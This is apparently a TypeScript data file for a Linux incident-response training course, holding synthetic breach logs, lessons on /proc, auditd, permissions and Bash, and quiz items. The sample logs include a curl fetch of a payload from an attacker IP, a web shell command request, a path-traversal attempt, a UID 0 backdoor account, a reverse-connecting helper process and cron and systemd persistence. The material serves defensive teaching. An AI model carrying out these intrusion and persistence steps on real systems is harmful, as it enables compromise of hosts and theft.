import type { ChapterItem } from '../types/studio';

export const SYNTHETIC_INCIDENT_FILES: Record<string, string> = {
  '/var/log/auth.log': `2026-03-01T02:14:01Z srv01 sshd[4101]: Failed password for invalid user admin from 203.0.113.55 port 51204 ssh2
2026-03-01T02:14:04Z srv01 sshd[4102]: Failed password for invalid user admin from 203.0.113.55 port 51209 ssh2
2026-03-01T02:14:09Z srv01 sshd[4105]: Failed password for root from 203.0.113.55 port 51218 ssh2
2026-03-01T02:14:15Z srv01 sshd[4108]: Failed password for devops from 203.0.113.55 port 51233 ssh2
2026-03-01T02:15:11Z srv01 sshd[4120]: Failed password for deploy from 198.51.100.77 port 44120 ssh2
2026-03-01T02:15:14Z srv01 sshd[4122]: Failed password for deploy from 198.51.100.77 port 44125 ssh2
2026-03-01T02:15:19Z srv01 sshd[4125]: Accepted publickey for deploy from 10.10.20.4 port 59812 ssh2
2026-03-01T02:18:02Z srv01 sudo[4201]:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx
2026-03-01T02:22:45Z srv01 sshd[4310]: Failed password for invalid user test from 203.0.113.55 port 52901 ssh2
2026-03-01T02:23:10Z srv01 sshd[4322]: Accepted password for backup from 198.51.100.77 port 44900 ssh2
2026-03-01T02:23:40Z srv01 sudo[4350]:   backup : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c curl http://198.51.100.77/p.sh
2026-03-01T02:24:05Z srv01 useradd[4388]: new user: name=svc_helper, UID=0, GID=0, home=/tmp/.cache, shell=/bin/bash`,

  '/var/log/nginx/access.log': `10.10.20.4 - - [01/Mar/2026:02:10:01 +0000] "GET /health HTTP/1.1" 200 15 "-" "curl/8.5.0"
203.0.113.55 - - [01/Mar/2026:02:13:11 +0000] "GET /.env HTTP/1.1" 404 162 "-" "python-requests/2.31.0"
203.0.113.55 - - [01/Mar/2026:02:13:12 +0000] "GET /wp-login.php HTTP/1.1" 404 162 "-" "python-requests/2.31.0"
198.51.100.77 - - [01/Mar/2026:02:20:05 +0000] "GET /api/export?file=../../etc/passwd HTTP/1.1" 403 189 "-" "Mozilla/5.0"
198.51.100.77 - - [01/Mar/2026:02:21:18 +0000] "POST /upload.php HTTP/1.1" 200 42 "-" "curl/8.4.0"
198.51.100.77 - - [01/Mar/2026:02:21:44 +0000] "GET /uploads/shell.php?cmd=id HTTP/1.1" 200 108 "-" "curl/8.4.0"`,

  '/var/log/audit/audit.log': `type=SYSCALL msg=audit(1740795820.112:891): arch=c000003e syscall=59 success=yes exit=0 auid=1002 uid=0 gid=0 euid=0 tty=pts1 comm="curl" exe="/usr/bin/curl" key="suspicious_exec"
type=PROCTITLE msg=audit(1740795820.112:891): proctitle=6375726C00687474703A2F2F3139382E35312E3130302E37372F702E7368
type=SYSCALL msg=audit(1740795845.400:895): arch=c000003e syscall=59 success=yes exit=0 auid=1002 uid=0 gid=0 euid=0 tty=pts1 comm="useradd" exe="/usr/sbin/useradd" key="identity"
type=PROCTITLE msg=audit(1740795845.400:895): proctitle=75736572616464002D6F002D750030007376635F68656C706572`,

  '/tmp/ps_snapshot.txt': `USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.2 169212 13200 ?        Ss   01:00   0:03 /sbin/init
www-data  1204  0.1  0.4  55210  8120 ?        S    01:02   0:01 nginx: worker process
root      4355  1.8  0.1  14200  3400 pts/1    S+   02:23   0:02 /tmp/.cache/helper -s 198.51.100.77 4444
root      4399  0.0  0.0   9200  1900 ?        Ss   02:24   0:00 /usr/sbin/sshd -D`,

  '/etc/passwd.sample': `root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
deploy:x:1001:1001:Deploy:/home/deploy:/bin/bash
backup:x:1002:1002:Backup User:/home/backup:/bin/bash
svc_helper:x:0:0:Unauthorized UID0:/tmp/.cache:/bin/bash`,

  '/tmp/persistence_inventory.txt': `/etc/cron.d/daily_healthcheck -> * * * * * root /tmp/.cache/helper --beacon
/home/backup/.ssh/authorized_keys -> ssh-ed25519 AAAAC3Nza... attacker@kali
/etc/systemd/system/sys-updater.service -> ExecStart=/dev/shm/.update
/usr/local/bin/ls -> TROJANIZED SHADOW BINARY IN PATH (before /usr/bin/ls)`,
};

export const FHS_PROC_NODES = [
  { path: '/bin & /usr/bin', role: 'Standard user binaries (ls, cat, bash, python3). Check PATH order for shadowing!' },
  { path: '/etc', role: 'Host configuration (/etc/passwd, /etc/shadow, /etc/sudoers, /etc/cron*, /etc/systemd/system).' },
  { path: '/var/log', role: 'System & service logs (auth.log, syslog, audit/audit.log, nginx/access.log).' },
  { path: '/tmp & /dev/shm', role: 'World-writable staging areas (Sticky bit 1777). Frequent attacker payload drop zones!' },
  { path: '/proc/<PID>/exe', role: 'Symlink to real executable even if deleted from disk ((deleted) still runs in RAM!).' },
  { path: '/proc/<PID>/cmdline & environ', role: 'Exact argv null-separated arguments and environment variables of a running process.' },
  { path: '/proc/<PID>/fd', role: 'Open file descriptors & sockets held by that PID (recover deleted open files!).' },
];

export const LINUX_BASH_CHAPTERS: ChapterItem[] = [
  {
    id: 'linux-quick-arch',
    trackId: 'linux',
    volumeOrPart: 'Part 0 & I: Quick Start & Internals (Q0–Q6, Ch 1–7)',
    code: 'Q0–Q6, Ch 1–7',
    title: 'OS Architecture, Syscalls, FHS, /proc, Inodes & File Forensics',
    subtitle: 'Streams (stdin/stdout/stderr), PATH hijacking, hard vs soft links, MACB timestamps & /proc/<PID>.',
    bookPages: 'Linux Book • pp. 1–135',
    recommendedWorkbench: 'linux-terminal',
    workbenchPresetLabel: 'Open Terminal & /proc Explorer',
    keyTools: ['strace', 'type -a', 'stat', 'ls -li', 'lsof', '/proc/<PID>', 'find'],
    steps: [
      {
        num: '01',
        title: 'PATH Shadowing & Redirection Streams (0, 1, 2)',
        practicalTakeaway:
          'Shells search $PATH left-to-right. If an attacker puts a fake `ls` in `/usr/local/bin`, `type -a ls` catches it! Understand `>` vs `2>&1` vs `/dev/null`.',
        samjho:
          'PATH ek priority list hai — jo folder list me pehle aayega wahi command chalega. `type -a` saare duplicate commands dikha deta hai.',
        commandOrSnippet: 'type -a ls\ncommand -v ssh\nfind /etc -name "*.conf" 2>/dev/null',
        tryIt: {
          id: 'try-fhs',
          label: 'Inspect /proc & Persistence',
          prompt: 'Run `cat /tmp/persistence_inventory.txt` inside Incident Terminal to spot PATH & cron persistence.',
          actionHint: 'Type: cat /tmp/persistence_inventory.txt',
        },
      },
      {
        num: '02',
        title: 'Inodes, Deleted-But-Running Files & MACB Timestamps',
        practicalTakeaway:
          'Even after `rm malware`, a running process keeps its inode open in `/proc/<PID>/fd` and `/proc/<PID>/exe (deleted)`. Check `stat` for Mtime vs Ctime (timetamp tampering leaves Ctime newer!).',
        commandOrSnippet: 'stat /bin/ls\nls -la /proc/4355/fd\nsha256sum /tmp/.cache/helper',
      },
    ],
    quiz: [
      {
        id: 'lq-1',
        question: 'If an attacker creates a trojanized `ls` binary in `/usr/local/bin` while `$PATH` has `/usr/local/bin:/usr/bin`, which command reveals ALL matching binaries in PATH?',
        options: ['pwd', 'type -a ls', 'stat ls', 'uname -a'],
        correctIndex: 1,
        explanation: '`type -a <cmd>` displays every match in PATH order as well as aliases or shell functions.',
        bookRef: 'Linux PATH Security',
      },
    ],
  },
  {
    id: 'linux-text-triage',
    trackId: 'linux',
    volumeOrPart: 'Part II & IV: Logs, auditd & Triage (Ch 8, 14–16)',
    code: 'Ch 8, 14–16',
    title: 'Regex, grep/awk/sed Pipelines & Breach Log Investigation',
    subtitle: 'Hunt brute-force IPs, RCE web shells, UID 0 backdoors & hex-encoded auditd PROCTITLE.',
    bookPages: 'Linux Book • pp. 136–260',
    recommendedWorkbench: 'linux-terminal',
    workbenchPresetLabel: 'Investigate Breach Dataset',
    keyTools: ['grep -E', 'awk', 'sort | uniq -c', 'journalctl', 'auditctl', 'decode-proctitle'],
    steps: [
      {
        num: '01',
        title: 'Triage auth.log & access.log in One Pipeline',
        practicalTakeaway:
          'Filter noisy logs fast using `grep` + `awk` + `sort | uniq -c | sort -nr` to isolate top attacking IPs and post-compromise sudo/useradd events.',
        commandOrSnippet: 'grep "Failed password" /var/log/auth.log\ngrep "useradd" /var/log/auth.log',
        tryIt: {
          id: 'try-triage',
          label: 'Run Triage Commands Live',
          prompt: 'Inside Incident Terminal, inspect `/var/log/auth.log`, `/var/log/nginx/access.log`, and decode `/var/log/audit/audit.log` hex proctitles!',
          actionHint: 'Click Quick Investigation Pills inside Incident Terminal.',
        },
      },
      {
        num: '02',
        title: 'auditd: auid (Who Logged In) vs uid (Who They Became)',
        practicalTakeaway:
          'Even after `sudo` changes `uid=0`, `auid` (audit UID = e.g. 1002 `backup`) remains locked for attribution! `proctitle` hex bytes decode null-delimited argv strings.',
        samjho:
          'Chor mask pehen ke `uid=0` (root) ban gaya, par `auid` uska asli Aadhaar card hai — woh nahi badalta!',
        commandOrSnippet: 'decode-proctitle 6375726C00687474703A2F2F3139382E35312E3130302E37372F702E7368',
      },
    ],
    quiz: [
      {
        id: 'lq-2',
        question: 'In an auditd SYSCALL record (`auid=1002 uid=0 euid=0`), what does `auid=1002` tell the investigator?',
        options: ['The network port used', 'The original authenticated user before sudo/privilege escalation', 'The parent PID of sshd', 'The exit code of the syscall'],
        correctIndex: 1,
        explanation: 'auid (Login/Audit UID) tracks the original login identity even when uid/euid becomes 0 via sudo or SUID.',
        bookRef: 'Linux Audit & Triage',
      },
    ],
  },
  {
    id: 'linux-perms-acl',
    trackId: 'linux',
    volumeOrPart: 'Part II & III: Permissions & Privilege Escalation (Ch 9–13)',
    code: 'Ch 9–13',
    title: 'Permissions, SUID/SGID/Sticky, umask, POSIX ACLs & Sudo',
    subtitle: 'Kernel UID 0 -> Owner -> Group -> Other evaluation, directory x-bit traversal & GTFOBins.',
    bookPages: 'Linux Book • pp. 160–215',
    recommendedWorkbench: 'linux-perms',
    workbenchPresetLabel: 'Open Permissions & ACL Simulator',
    keyTools: ['chmod 4755 / 1777', 'umask 022', 'getfacl / setfacl', 'sudo -l', 'getcap'],
    steps: [
      {
        num: '01',
        title: 'Kernel Permission Evaluation Stops at First Category Match',
        practicalTakeaway:
          'If you ARE the Owner and Owner has `000` (---) while Group/Other have `rwx`, the kernel STILL DENIES you! It checks UID 0 -> Owner -> Group -> Other and stops on the first matching category.',
        samjho:
          'Agar file ke owner ki permission `---` hai aur group ki `rwx`, tab bhi owner ko access DENY hoga kyunki kernel Owner rule match hote hi aage check band kar deta hai!',
        commandOrSnippet: 'chmod 4755 /usr/bin/passwd   # SUID (s in owner x)\nchmod 1777 /tmp              # Sticky bit (only owner deletes own files)',
        tryIt: {
          id: 'try-eval',
          label: 'Test Owner Lockout Edge Case',
          prompt: 'Set Owner=--- and Group=rwx inside Permissions Lab, then test access as the File Owner!',
          actionHint: 'Click "Owner --- vs Group rwx" preset in Permissions Lab.',
        },
      },
      {
        num: '02',
        title: 'POSIX ACL Mask Clips Group & Named Users (#effective)',
        practicalTakeaway:
          'Even if `setfacl -m u:alice:rwx` is set, if the ACL `mask` is `r--`, Alice only gets `#effective:r--`. Always check mask with `getfacl`!',
        commandOrSnippet: 'setfacl -m u:alice:rwx secret.txt\ngetfacl secret.txt',
      },
    ],
    quiz: [
      {
        id: 'lq-3',
        question: 'Why does `/tmp` have permission `1777` (drwxrwxrwt) instead of `0777`?',
        options: ['To make files executable automatically', 'Sticky bit (1) prevents users from deleting files owned by other users in /tmp', 'To grant SUID root to scripts in /tmp', 'To compress logs inside /tmp'],
        correctIndex: 1,
        explanation: 'Without Sticky bit (1), anyone with write+execute on `/tmp` could unlink files created by other users including root.',
        bookRef: 'Linux Ch 9',
      },
    ],
  },
  {
    id: 'linux-bash-scripting',
    trackId: 'linux',
    volumeOrPart: 'Part V: Bash Scripting & Automation (B0–B19)',
    code: 'B0–B19',
    title: 'Bash Scripting: Strict Mode, [[ ]], Loops, Functions & Cron',
    subtitle: 'Safe quoting `"$var"`, exit codes `$?`, regex matching `[[ =~ ]]`, traps & scheduling.',
    bookPages: 'Linux Book • pp. 261–334',
    recommendedWorkbench: 'linux-bash',
    workbenchPresetLabel: 'Open Bash & Regex Lab',
    keyTools: ['set -euo pipefail', '[[ ... ]]', '${var:-default}', 'trap', 'crontab'],
    steps: [
      {
        num: '01',
        title: 'Defensive Header & Quoting Variables',
        practicalTakeaway:
          'Start production security scripts with `set -euo pipefail` so undefined variables and failed piped commands fail loudly instead of silently deleting files.',
        commandOrSnippet: '#!/usr/bin/env bash\nset -euo pipefail\ntarget="${1:?Usage: $0 <logfile>}"\necho "Scanning: $target"',
        tryIt: {
          id: 'try-bash',
          label: 'Test Regex & Cron Live',
          prompt: 'Run `grep -E` patterns directly against the synthetic logs and decode 5-field cron schedules in Bash Lab.',
          actionHint: 'Switch between Regex Matcher and Cron Decoder tabs.',
        },
      },
      {
        num: '02',
        title: 'String vs Numeric Comparisons in [[ ]]',
        practicalTakeaway:
          'In Bash, `-eq / -gt / -lt` compare integers, while `== / != / =~` compare strings & regex! Inside `[[ ... ]]`, word-splitting does not break spaces, unlike legacy `[ ... ]`.',
        commandOrSnippet: 'if [[ "$ip" =~ ^203\\.0\\.113\\. ]] && [[ "$fails" -gt 3 ]]; then\n  echo "ALERT: Brute force from $ip"\nfi',
      },
    ],
    quiz: [
      {
        id: 'lq-4',
        question: 'In a Bash script, what does `$?` hold immediately after running a command?',
        options: ['The PID of the last background job', 'The exit status code (0 = success, non-zero = error)', 'The number of command-line arguments', 'The current username'],
        correctIndex: 1,
        explanation: 'Every command returns an exit code stored in `$?`: 0 indicates success, 1–255 indicates an error condition.',
        bookRef: 'Bash B3',
      },
    ],
  },
];
